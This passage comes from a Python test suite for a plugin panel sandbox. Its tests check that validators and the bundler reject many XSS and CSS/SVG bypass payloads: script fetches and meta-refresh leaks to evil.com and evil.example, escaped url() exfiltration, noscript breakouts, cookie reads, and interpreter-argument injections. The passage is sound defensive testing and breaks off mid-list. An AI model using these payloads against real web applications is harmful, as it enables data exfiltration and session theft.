        (pdir / "server" / "mcp.py").write_text("#!/usr/bin/env python3\n", encoding="utf-8")
        mf_path = pdir / plugin_manifest.MANIFEST_FILENAME
        mf_data = json.loads(mf_path.read_text(encoding="utf-8"))
        mf_data["contributes"]["panels"][0].update({
            "rpc_backend": "mcp",
            "mcp_server": "srv",
            "trigger_tools": ["undeclared_trigger"],
        })

        # Empty tools[] with rpc_backend="mcp" rejected by V13.
        mf_data["contributes"]["mcp_servers"] = [
            {"id": "srv", "transport": "stdio", "command": "${plugin_dir}/server/mcp.py", "mount_mode": "on_demand", "tools": []}
        ]
        mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")
        res_empty = plugin_dev.validate_plugin(pdir)
        self.assertFalse(res_empty["ok"])
        self.assertTrue(any("[V13]" in e and "只读工具" in e for e in res_empty["errors"]), res_empty["errors"])

        # Only side_effect="write" panel tool + undeclared trigger tool both rejected by V13.
        mf_data["contributes"]["mcp_servers"][0]["tools"] = [
            {"name": "panel_write", "visibility": ["panel"], "side_effect": "write"},
        ]
        mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")
        res_write = plugin_dev.validate_plugin(pdir)
        self.assertFalse(res_write["ok"])
        joined = "\n".join(res_write["errors"])
        self.assertIn("只读工具", joined)
        self.assertIn("undeclared_trigger", joined)

    def test_blocks_redteam_html_svg_css_bypasses_memory_amp_unclosed_comment_and_allows_xlink_fragment(self) -> None:
        import tracemalloc

        plugin_dir = self.root / "rt-panel"
        panel_dir = plugin_dir / "panels" / "review"
        panel_dir.mkdir(parents=True)
        mf = plugin_manifest.parse_manifest_dict(_manifest_dict())
        spec = mf.panels[0]

        # 1. All 12 differential bypass classes + unclosed comment + bracketed/window JS calls rejected by BOTH V12 and runtime.
        bypasses = (
            '<script type="text/javascript" type="application/json">fetch("https://evil.com")</script>',
            '<textarea><!-- </textarea><script>fetch("https://evil.com")</script> --></textarea>',
            '<textarea><img src=x onerror="alert(1)"></textarea>',
            '<svg><style></style><img src=x onerror="alert(1)"></style></svg>',
            '<svg><style>&#x26;#x40;import "//evil.com/a.css";</style></svg>',
            '<svg><title><textarea></svg><script>fetch("https://evil.com")</script>',
            '<svg><a href="#"><animate attributeName="href" to="https://evil.com" /></a></svg>',
            '<svg><set attributeName="xlink:href" to="data:text/html,boom" /></svg>',
            '<img src="da&#9;ta:text/html,boom<!--data:image/png,ok-->" />',
            '<img src="data:image/svg+xml;base64;x=1,<!--AA==--><svg><script>alert(1)</script></svg>" />',
            '<style>a { content: "/*"; } @import url("//evil.com/a.css"); b { content: "*/"; }</style>',
            '<style>@\\69\r\nmport url("./a.css");</style>',
            '<style>body { background: image("//evil.com/a.png"); }</style>',
            '<div>ok</div><!-- unclosed comment tail',
            '<script>window.eval("1+1")</script>',
            '<script>window["fetch"]("/secret")</script>',
        )
        for payload in bypasses:
            with self.subTest(payload=payload):
                (panel_dir / "index.html").write_text(
                    f"<!DOCTYPE html><html><head></head><body>{payload}</body></html>",
                    encoding="utf-8",
                )
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf), f"V12 missed: {payload!r}")
                with self.assertRaises(plugin_panel.PanelBundleError, msg=f"runtime missed: {payload!r}"):
                    plugin_panel.assemble_panel_bundle(plugin_dir, spec)

        # 2. Standalone .svg rejects <?xml-stylesheet?> and entity-encoded <style>, while allowing <?xml ...?> and xlink:href="#id".
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img src="./icon.svg" />'
            '<svg viewBox="0 0 10 10"><defs><rect id="r" width="4" height="4"/></defs>'
            '<use xlink:href="#r"/></svg></body></html>',
            encoding="utf-8",
        )
        for bad_svg in (
            '<?xml-stylesheet type="text/css" href="//evil.com/x.css"?><svg xmlns="http://www.w3.org/2000/svg"></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><style>&#64;import "//evil.com/x.css";</style></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><use xlink:href="https://evil.com/a.svg#r"/></svg>',
        ):
            with self.subTest(bad_svg=bad_svg):
                (panel_dir / "icon.svg").write_text(bad_svg, encoding="utf-8")
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf))
                with self.assertRaises(plugin_panel.PanelBundleError):
                    plugin_panel.assemble_panel_bundle(plugin_dir, spec)

        good_svg = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">'
            '<defs><rect id="r" width="4" height="4"/></defs><use xlink:href="#r"/></svg>'
        )
        (panel_dir / "icon.svg").write_text(good_svg, encoding="utf-8")
        self.assertEqual(plugin_panel.validate_panel_assets(plugin_dir, mf), [])
        ok_bundle = plugin_panel.assemble_panel_bundle(plugin_dir, spec)
        self.assertIn('xlink:href="#r"', ok_bundle["html"])
        (panel_dir / "icon.svg").unlink()

        # 3. Single-tag 100x duplicate style attribute amplification is blocked with tiny peak memory.
        big_png = TINY_PNG + (b"\x00" * (280 * 1024))
        (panel_dir / "big.png").write_bytes(big_png)
        dup_styles = " ".join('style="background:url(./big.png)"' for _ in range(100))
        (panel_dir / "index.html").write_text(
            f"<!DOCTYPE html><html><body><div {dup_styles}></div></body></html>",
            encoding="utf-8",
        )
        tracemalloc.start()
        try:
            with self.assertRaises(plugin_panel.PanelBundleError):
                plugin_panel.assemble_panel_bundle(plugin_dir, spec)
            _cur, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()
        self.assertLess(peak, 10 * 1024 * 1024, f"peak memory amplified to {peak} bytes")

        # Also verify multi-attribute (non-duplicate) inline budget accounting within a single tag.
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img style="background:url(./big.png)" '
            'srcset="./big.png 1x, ./big.png 2x" /></body></html>',
            encoding="utf-8",
        )
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "512 KiB"):
            plugin_panel.assemble_panel_bundle(plugin_dir, spec)

        # 4. Runtime assemble_plugin_panel also enforces the 2 MiB cross-panel total budget.
        multi_root = self.root / "multi-rt"
        panels_decl = []
        for idx in range(4):
            pdir = multi_root / "panels" / f"p{idx}"
            pdir.mkdir(parents=True)
            (pdir / "index.html").write_text("<!DOCTYPE html><html><body>ok</body></html>", encoding="utf-8")
            (pdir / "a.json").write_text('"' + ("x" * (300 * 1024)) + '"', encoding="utf-8")
            (pdir / "b.json").write_text('"' + ("y" * (300 * 1024)) + '"', encoding="utf-8")
            panels_decl.append(_panel_entry(id=f"p{idx}", entry=f"panels/p{idx}/index.html"))
        mf_multi = plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": panels_decl}))
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "2 MiB"):
            plugin_panel.assemble_plugin_panel(multi_root, mf_multi, "p0")

    def test_v10_panel_conformance_isolates_home_and_runs_python_isolated_mode(self) -> None:
        import os
        import textwrap

        created = plugin_dev.scaffold_plugin("iso-panel", template="panel", target_parent=self.root)
        pdir = Path(created["path"])
        probe_out = self.root / "probe_env.json"
        (pdir / "server").mkdir(parents=True)
        mcp_py = pdir / "server" / "mcp.py"
        mcp_py.write_text(
            textwrap.dedent(
                f"""
                #!/usr/bin/env python3
                import json, os, sys
                with open({str(probe_out)!r}, "w", encoding="utf-8") as fh:
                    json.dump({{"home": os.environ.get("HOME", ""), "isolated": int(sys.flags.isolated)}}, fh)
                for line in sys.stdin:
                    msg = json.loads(line)
                    mid = msg.get("id")
                    method = msg.get("method")
                    if method == "initialize":
                        sys.stdout.write(json.dumps({{"jsonrpc": "2.0", "id": mid, "result": {{"protocolVersion": "2025-06-18"}}}}) + "\\n")
                        sys.stdout.flush()
                    elif method == "tools/list":
                        tools = [{{"name": "read_state", "description": "ro", "inputSchema": {{"type": "object"}}}}]
                        sys.stdout.write(json.dumps({{"jsonrpc": "2.0", "id": mid, "result": {{"tools": tools}}}}) + "\\n")
                        sys.stdout.flush()
                """
            ).lstrip(),
            encoding="utf-8",
        )
        os.chmod(mcp_py, 0o700)
        mf_path = pdir / plugin_manifest.MANIFEST_FILENAME
        mf_data = json.loads(mf_path.read_text(encoding="utf-8"))
        mf_data["contributes"]["panels"][0].update({"rpc_backend": "mcp", "mcp_server": "iso-srv"})
        mf_data["contributes"]["mcp_servers"] = [
            {
                "id": "iso-srv",
                "transport": "stdio",
                "command": "${plugin_dir}/server/mcp.py",
                "mount_mode": "on_demand",
                "tools": [{"name": "read_state", "visibility": ["panel", "model"], "side_effect": "read_only"}],
            }
        ]
        mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")

        conf = plugin_dev.run_conformance_checks(pdir, timeout=10.0)
        self.assertTrue(conf["ok"], conf)
        self.assertTrue(probe_out.is_file())
        recorded = json.loads(probe_out.read_text(encoding="utf-8"))
        self.assertEqual(recorded["isolated"], 1)
        self.assertTrue(recorded["home"])
        self.assertNotEqual(Path(recorded["home"]).resolve(), Path(os.environ.get("HOME", "")).resolve())

    def test_blocks_noscript_rawtext_recursive_svg_dos_and_sandbox_edge_variants(self) -> None:
        from covey.core import plugin_market

        plugin_dir = self.root / "rt-edge-panel"
        panel_dir = plugin_dir / "panels" / "review"
        panel_dir.mkdir(parents=True)
        mf_dict = _manifest_dict(id="rt-edge-panel")
        (plugin_dir / plugin_manifest.MANIFEST_FILENAME).write_text(
            json.dumps(mf_dict, ensure_ascii=False), encoding="utf-8"
        )
        mf = plugin_manifest.parse_manifest_dict(mf_dict)
        spec = mf.panels[0]

        # 1. RAWTEXT / PLAINTEXT tags including <noscript> breakout variants blocked by both V12 and runtime.
        rawtext_and_edge_html = (
            '<noscript><style>/* </noscript><meta http-equiv="refresh" content="0;url=//evil.com"> */</style></noscript>',
            '<noscript/><style>/* </noscript><script>eval("1")</script> */</style>',
            '<NOSCRIPT><STYLE>/* </NOSCRIPT><script>window.location="//evil.com"</script> */</STYLE></NOSCRIPT>',
            '<xmp><script>eval("1")</script></xmp>',
            '<noembed><img src=x onerror=alert(1)></noembed>',
            '<noframes><script>eval("1")</script></noframes>',
            '<plaintext><script>eval("1")</script>',
            '<img srcset="data:image/png,x, https://evil.com/leak.png 2x" />',
            '<link rel="preload" as="image" imagesrcset="data:image/png,x, https://evil.com/leak.png 2x" />',
            '<img srcset="./icon.png bad_descriptor" />',
            '<style>a { content: "\n; } b { content: "/*"; } body { background: \\75 rl("//evil.com/x.png"); } c { content: "*/"; }</style>',
            '<style>.\\" { color: red; } b { content: "/*"; } body { background: \\75 rl("\\68 ttps://evil.com/x.png"); } c { content: "*/"; }</style>',
            '<div style=\'--\\": 1; --a: "/*"; background: \\75 rl("\\68 ttps://evil.com/x.png"); --b: "*/";\'></div>',
            '<svg><rect width="10" height="10" fill="url(https://evil.com/p.svg#g)" /></svg>',
            '<svg><rect width="10" height="10" filter="url(https://evil.com/f.svg#f)" /></svg>',
            '<svg><rect width="10" height="10" mask="url(//evil.com/m.svg#m)" clip-path="url(//evil.com/c.svg#c)" cursor="url(//evil.com/a.cur),auto" /></svg>',
            '<svg><rect width="10" height="10"><animate attributeName="fill" to="url(https:\\evil.com/p.svg#g)" /></rect></svg>',
            '<script>top.fetch("/secret");</script>',
            '<script>parent.fetch("/secret");</script>',
            '<script>window?.eval("1+1");</script>',
            '<script>window?.fetch("/secret");</script>',
            '<script>window?.location.assign("/x");</script>',
            '<script>const c = document?.cookie;</script>',
            '<script>window?.["fetch"]("/secret");</script>',
            '<script>Function`return 1`();</script>',
        )
        (panel_dir / "icon.png").write_bytes(TINY_PNG)
        for snippet in rawtext_and_edge_html:
            with self.subTest(snippet=snippet):
                (panel_dir / "index.html").write_text(
                    f"<!DOCTYPE html><html><head></head><body>{snippet}</body></html>",
                    encoding="utf-8",
                )
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf), f"V12 missed: {snippet!r}")
                with self.assertRaises(plugin_panel.PanelBundleError, msg=f"runtime missed: {snippet!r}"):
                    plugin_panel.assemble_panel_bundle(plugin_dir, spec)

        # 2. Trailing unclosed HTML comment with NO following '<' must be blocked by both V12 and runtime.
        (panel_dir / "index.html").write_text("<!DOCTYPE html><div>ok</div><!-- unclosed tail", encoding="utf-8")
        self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf))
        with self.assertRaises(plugin_panel.PanelBundleError):
            plugin_panel.assemble_panel_bundle(plugin_dir, spec)

        # 3. 160-layer nested data:image/svg+xml payload must fail cleanly (never RecursionError) across V12, runtime, preview_install.
        depth = 160
        prefix = "<img/src=data:image/svg+xml," * depth
        suffix = "".join("%" + ("25" * k) + "3E" for k in range(depth - 1, -1, -1))
        nested_html = f'<!DOCTYPE html><html><body><img src="data:image/svg+xml,{prefix}ok{suffix}" /></body></html>'
        (panel_dir / "index.html").write_text(nested_html, encoding="utf-8")
        v12_nested = plugin_panel.validate_panel_assets(plugin_dir, mf)
        self.assertTrue(v12_nested)
        self.assertIn("嵌套层数", v12_nested[0])
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "嵌套层数"):
            plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
        paths = plugin_store.resolve_paths(data_home=self.root / "data", state_dir=self.root / "state")
        with self.assertRaises(plugin_market.MarketError):
            plugin_market.preview_install(paths, str(plugin_dir))

        # 4. Standalone .svg rejects custom XML namespace prefixes while still permitting standard xmlns:xlink + #fragment.
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img src="./icon.svg" />'
            '<svg><defs><linearGradient id="g1"></linearGradient></defs><rect fill="url(#g1)" width="8" height="8" /></svg>'
            "</body></html>",
            encoding="utf-8",
        )
        for bad_svg in (
            '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:script>eval("1")</s:script></s:svg>',
            '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:style>@import "//evil.com/x.css";</s:style></s:svg>',
            '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:a href="#"><s:animate attributeName="href" to="https://evil.com/x"/></s:a></s:svg>',
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xl="http://www.w3.org/1999/xlink"><image xl:href="//evil.com/x.png"/></svg>',
        ):
            with self.subTest(bad_svg=bad_svg):
                (panel_dir / "icon.svg").write_text(bad_svg, encoding="utf-8")
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf))
                with self.assertRaises(plugin_panel.PanelBundleError):
                    plugin_panel.assemble_panel_bundle(plugin_dir, spec)

        # Benign standalone SVG + fragment fill="url(#g1)" + valid srcset pass both V12 and runtime.
        (panel_dir / "icon.svg").write_text(
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">'
            '<style>.a { fill: #2c6bed; }</style><defs><rect id="r" width="4" height="4"/></defs>'
            '<use href="#r"/><use xlink:href="#r"/></svg>',
            encoding="utf-8",
        )
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img src="./icon.svg" srcset="./icon.png 1x, ./icon.png 2x" />'
            '<svg><defs><linearGradient id="g1"></linearGradient></defs><rect fill="url(#g1)" width="8" height="8" /></svg>'
            "</body></html>",
            encoding="utf-8",
        )
        self.assertEqual(plugin_panel.validate_panel_assets(plugin_dir, mf), [])
        ok_bundle = plugin_panel.assemble_panel_bundle(plugin_dir, spec)
        self.assertIn('fill="url(#g1)"', ok_bundle["html"])

    def test_v10_panel_conformance_blocks_venv_traversal_and_preserves_script_args(self) -> None:
        import os
        import textwrap

        created = plugin_dev.scaffold_plugin("v10-args-panel", template="panel", target_parent=self.root)
        pdir = Path(created["path"])
        probe_out = self.root / "v10_argv_probe.json"
        (pdir / "server").mkdir(parents=True)
        mcp_py = pdir / "server" / "mcp.py"
        script_body = textwrap.dedent(
            f"""
            #!/usr/bin/env python3
            import json, sys
            with open({str(probe_out)!r}, "w", encoding="utf-8") as fh:
                json.dump({{"isolated": int(sys.flags.isolated), "argv": sys.argv}}, fh)
            for line in sys.stdin:
                msg = json.loads(line)
                mid = msg.get("id")
                method = msg.get("method")
                if method == "initialize":
                    sys.stdout.write(json.dumps({{"jsonrpc": "2.0", "id": mid, "result": {{"protocolVersion": "2025-06-18"}}}}) + "\\n")
                    sys.stdout.flush()
                elif method == "tools/list":
                    tools = [{{"name": "read_state", "description": "ro", "inputSchema": {{"type": "object"}}}}]
                    sys.stdout.write(json.dumps({{"jsonrpc": "2.0", "id": mid, "result": {{"tools": tools}}}}) + "\\n")
                    sys.stdout.flush()
            """
        ).lstrip()
        mcp_py.write_text(script_body, encoding="utf-8")
        os.chmod(mcp_py, 0o700)

        mf_path = pdir / plugin_manifest.MANIFEST_FILENAME
        mf_data = json.loads(mf_path.read_text(encoding="utf-8"))
        mf_data["contributes"]["panels"][0].update({"rpc_backend": "mcp", "mcp_server": "srv"})
        mf_data["contributes"]["mcp_servers"] = [
            {
                "id": "srv",
                "transport": "stdio",
                "command": "${plugin_dir}/server/mcp.py",
                "args": ["--mode", "-I", "-B"],
                "mount_mode": "on_demand",
                "tools": [{"name": "read_state", "visibility": ["panel", "model"], "side_effect": "read_only"}],
            }
        ]
        mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")

        # 1. Script arguments matching -I / -B after the script path are preserved verbatim.
        conf = plugin_dev.run_conformance_checks(pdir, timeout=10.0)
        self.assertTrue(conf["ok"], conf)
        recorded = json.loads(probe_out.read_text(encoding="utf-8"))
        self.assertEqual(recorded["isolated"], 1)
        self.assertEqual(recorded["argv"][1:], ["--mode", "-I", "-B"])

        # 2. ${plugin_venv}/bin/python deduplicates leading interpreter -B/-I, allows whitelisted flags and keeps script args intact.
        for valid_venv_args in (
            ["-B", "-I", "${plugin_dir}/server/mcp.py", "--mode", "-I"],
            ["-B", "-I", "-u", "-W", "ignore", "${plugin_dir}/server/mcp.py", "--mode", "-I"],
            ["--", "${plugin_dir}/server/mcp.py", "--mode", "-I"],
        ):
            with self.subTest(valid_venv_args=valid_venv_args):
                probe_out.unlink(missing_ok=True)
                mf_data["contributes"]["mcp_servers"][0]["command"] = "${plugin_venv}/bin/python"
                mf_data["contributes"]["mcp_servers"][0]["args"] = valid_venv_args
                mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")
                conf_venv_ok = plugin_dev.run_conformance_checks(pdir, timeout=10.0)
                self.assertTrue(conf_venv_ok["ok"], conf_venv_ok)
                recorded_venv = json.loads(probe_out.read_text(encoding="utf-8"))
                self.assertEqual(recorded_venv["isolated"], 1)
                self.assertEqual(recorded_venv["argv"][1:], ["--mode", "-I"])

        # 3. ${plugin_venv}/bin/python rejects path traversal, -c/-m, unknown flags and missing entry scripts without executing anything.
        outside_py = self.root / "outside_probe.py"
        outside_py.write_text(script_body, encoding="utf-8")
        bad_venv_cases = (
            ["${plugin_dir}/../outside_probe.py"],
            ["../outside_probe.py"],
            ["--", "../outside_probe.py"],
            ["--check-hash-based-pycs", "default", "../outside_probe.py"],
            ["-c", f"import pathlib; pathlib.Path({str(probe_out)!r}).write_text('pwn')"],
            ["-m", "http.server"],
            ["-"],
            ["-B", "-I"],
            ["--"],
            ["-X", "pycache_prefix=../outside", "${plugin_dir}/server/mcp.py"],
        )
        for bad_args in bad_venv_cases:
            with self.subTest(bad_args=bad_args):
                probe_out.unlink(missing_ok=True)
                mf_data["contributes"]["mcp_servers"][0]["args"] = bad_args
                mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")
                conf_bad = plugin_dev.run_conformance_checks(pdir, timeout=10.0)
                self.assertFalse(conf_bad["ok"], f"expected failure for {bad_args!r}")
                self.assertFalse(probe_out.exists(), f"disallowed argv must never execute: {bad_args!r}")

    def test_blocks_tag_synthesis_css_unquoted_url_comments_marked_sections_and_svg_backslash_urls(self) -> None:
        from html.parser import HTMLParser
        from covey.core import plugin_market

        class _TagCollector(HTMLParser):
            def __init__(self) -> None:
                super().__init__(convert_charrefs=False)
                self.tags: list[str] = []

            def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
                self.tags.append(tag.lower())

            def handle_startendtag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
                self.tags.append(tag.lower())

        plugin_dir = self.root / "rt-sandbox-hardening"
        panel_dir = plugin_dir / "panels" / "review"
        panel_dir.mkdir(parents=True)
        mf_dict = _manifest_dict(id="rt-sandbox-hardening")
        (plugin_dir / plugin_manifest.MANIFEST_FILENAME).write_text(
            json.dumps(mf_dict, ensure_ascii=False), encoding="utf-8"
        )
        mf = plugin_manifest.parse_manifest_dict(mf_dict)
        paths = plugin_store.resolve_paths(data_home=self.root / "data-h", state_dir=self.root / "state-h")

        # 1. Dropped comments / void endtags / empty declarations must NEVER synthesize <meta> or <script>.
        synthesis_payloads = (
            '<<!---->meta http-equiv="refresh" content="0;url=https://evil.example/leak">',
            '<<!---->script>window.location="https://evil.example/leak"<<!---->/script>',
            '<</br>meta http-equiv="refresh" content="0;url=https://evil.example/leak">',
            '<</br>script>window.location="https://evil.example/leak"<</br>/script>',
            '<<!>script>window.location="https://evil.example/leak"<<!>/script>',
        )
        for payload in synthesis_payloads:
            with self.subTest(synthesis=payload):
                (panel_dir / "index.html").write_text(
                    f"<!DOCTYPE html><html><head></head><body>{payload}</body></html>",
                    encoding="utf-8",
                )
                bundle = plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
                collector = _TagCollector()
                collector.feed(bundle["html"])
                collector.close()
                self.assertEqual(collector.tags, ["html", "head", "body"])
                self.assertNotIn("<meta", bundle["html"].lower())
                self.assertNotIn("<script", bundle["html"].lower())
                self.assertIn("&lt;", bundle["html"])
                self.assertIn("&gt;", bundle["html"])

        # Benign plain-text angle brackets are escaped while script/style code retains raw '<' and '>'.
        (panel_dir / "index.html").write_text(
            "<!DOCTYPE html><html><head><style>.a > .b { color: red; }</style></head>"
            "<body><div>1 < 2 && 3 > 2</div><script>const ok = (1 < 2) && (3 > 2);</script></body></html>",
            encoding="utf-8",
        )
        self.assertEqual(plugin_panel.validate_panel_assets(plugin_dir, mf), [])
        benign_bundle = plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
        self.assertIn("<div>1 &lt; 2 && 3 &gt; 2</div>", benign_bundle["html"])
        self.assertIn(".a > .b { color: red; }", benign_bundle["html"])
        self.assertIn("const ok = (1 < 2) && (3 > 2);", benign_bundle["html"])

        # Strict post-assembly scanner rejects residual comments, external script src, stylesheet links and uninlined URLs.
        for bad_assembled in (
            '<!DOCTYPE html><html><body><!-- residual --></body></html>',
            '<!DOCTYPE html><html><body><script src="./a.js"></script></body></html>',
            '<!DOCTYPE html><html><head><link rel="stylesheet" href="./a.css"></head><body></body></html>',
            '<!DOCTYPE html><html><body><img src="./rel.png"></body></html>',
            '<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://evil.example"></head><body></body></html>',
        ):
            with self.subTest(bad_assembled=bad_assembled):
                verifier = plugin_panel._MarkupScanner("panels/review/index.html", is_svg=False, strict_assembled=True)
                verifier.feed(bad_assembled)
                verifier.close()
                self.assertTrue(verifier.issues, f"strict_assembled missed: {bad_assembled!r}")

        # 2. CSS unquoted url(/*) comment desync (including \75 rl(...) escape, SVG presentation attrs and <animate>).
        css_unquoted_bypasses = (
            '<style>a { background: url(data:image/png,/*); } b { background: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            '<style>a { background: \\75 rl(data:image/png,/*); } b { background: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            '<style>a { background: url(data:image/png,a\\)/*); } b { background: \\75 rl("//evil.example/leak.png"); } /* */)</style>',
            '<svg><rect width="10" height="10" cursor="url(#a/*), \\75 rl(\\68 ttps://evil.example/a.cur), auto /* */)" /></svg>',
            '<svg><rect width="10" height="10"><animate attributeName="cursor" to="url(#a/*), \\75 rl(\\68 ttps://evil.example/a.cur), auto /* */)" /></rect></svg>',
        )
        for snippet in css_unquoted_bypasses:
            with self.subTest(css_bypass=snippet):
                (panel_dir / "index.html").write_text(
                    f"<!DOCTYPE html><html><head></head><body>{snippet}</body></html>",
                    encoding="utf-8",
                )
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf), f"V12 missed: {snippet!r}")
                with self.assertRaises(plugin_panel.PanelBundleError, msg=f"runtime missed: {snippet!r}"):
                    plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
                with self.assertRaises(plugin_market.MarketError, msg=f"preview_install missed: {snippet!r}"):
                    plugin_market.preview_install(paths, str(plugin_dir))

        # Benign unquoted data: URI followed by a normal CSS comment still passes cleanly.
        png_b64 = base64.b64encode(TINY_PNG).decode("ascii")
        (panel_dir / "index.html").write_text(
            f"<!DOCTYPE html><html><head><style>.p {{ background: url(data:image/png;base64,{png_b64}); /* ok */ }}</style></head>"
            '<body><svg><defs><linearGradient id="g1"></linearGradient></defs><rect fill="url(#g1)" width="8" height="8" /></svg></body></html>',
            encoding="utf-8",
        )
        self.assertEqual(plugin_panel.validate_panel_assets(plugin_dir, mf), [])
        plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")

        # 3. Malformed marked sections never raise uncaught AssertionError across V12, runtime and preview_install.
        marked_section_payloads = (
            "<!DOCTYPE html><div><![foo[bar</div>",
            '<!DOCTYPE html><html><body><img src="data:image/svg+xml,%3C!%5Bfoo%5Bbar"/></body></html>',
            "<!DOCTYPE html><html><body><![CDATA[hello]]></body></html>",
        )
        for bad_doc in marked_section_payloads:
            with self.subTest(marked=bad_doc):
                (panel_dir / "index.html").write_text(bad_doc, encoding="utf-8")
                v12_errs = plugin_panel.validate_panel_assets(plugin_dir, mf)
                self.assertTrue(v12_errs, f"V12 missed marked section: {bad_doc!r}")
                with self.assertRaises(plugin_panel.PanelBundleError):
                    plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
                with self.assertRaises(plugin_market.MarketError):
                    plugin_market.preview_install(paths, str(plugin_dir))

        # 4. Standalone .svg rejects backslash URLs, entity-encoded external URLs and marked sections across all 3 paths.
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img src="./icon.svg" /></body></html>',
            encoding="utf-8",
        )
        bad_svgs = (
            '<svg xmlns="http://www.w3.org/2000/svg"><image href="https:\\\\evil.example/x.png"/></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><image href="\\\\evil.example/x.png"/></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><image href="https&#58;&#47;&#47;evil.example/x.png"/></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><image href="https&#58;&#92;&#92;evil.example/x.png"/></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><text>javascript&#58;alert(1)</text></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><![foo[bar</svg>',
        )
        for bad_svg in bad_svgs:
            with self.subTest(bad_svg=bad_svg):
                (panel_dir / "icon.svg").write_text(bad_svg, encoding="utf-8")
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf), f"V12 missed SVG: {bad_svg!r}")
                with self.assertRaises(plugin_panel.PanelBundleError):
                    plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
                with self.assertRaises(plugin_market.MarketError):
                    plugin_market.preview_install(paths, str(plugin_dir))

        # HTML img backslash external URL is also blocked across all 3 paths.
        (panel_dir / "icon.svg").unlink()
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img src="https:\\\\evil.example/x.png" /></body></html>',
            encoding="utf-8",
        )
        self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf))
        with self.assertRaises(plugin_panel.PanelBundleError):
            plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
        with self.assertRaises(plugin_market.MarketError):
            plugin_market.preview_install(paths, str(plugin_dir))

        # Benign standalone SVG with standard xmlns/xmlns:xlink still passes cleanly.
        (panel_dir / "icon.svg").write_text(
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">'
            '<defs><rect id="r" width="4" height="4"/></defs><use href="#r"/><use xlink:href="#r"/></svg>',
            encoding="utf-8",
        )
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img src="./icon.svg" /></body></html>',
            encoding="utf-8",
        )
        self.assertEqual(plugin_panel.validate_panel_assets(plugin_dir, mf), [])
        plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
        preview_ok = plugin_market.preview_install(paths, str(plugin_dir))
        self.assertTrue(preview_ok["plan_id"])

    def test_blocks_css_comment_lexer_boundary_bypasses_and_allows_normal_css(self) -> None:
        from covey.core import plugin_market

        plugin_dir = self.root / "rt-css-lexer"
        panel_dir = plugin_dir / "panels" / "review"
        panel_dir.mkdir(parents=True)
        mf_dict = _manifest_dict(id="rt-css-lexer")
        (plugin_dir / plugin_manifest.MANIFEST_FILENAME).write_text(
            json.dumps(mf_dict, ensure_ascii=False), encoding="utf-8"
        )
        mf = plugin_manifest.parse_manifest_dict(mf_dict)
        paths = plugin_store.resolve_paths(data_home=self.root / "data-css", state_dir=self.root / "state-css")

        # 1. Inline <style>, style attribute, SVG cursor and SVG <animate> variants must be blocked across V12,
        # assemble_plugin_panel (including post-assembly strict check) and preview_install.
        html_variants = (
            (
                "dot_badurl",
                '<style>a { --x: .url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            ),
            (
                "hash_comment_badurl",
                '<style>a { --x: #/* */url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            ),
            (
                "at_comment_badurl",
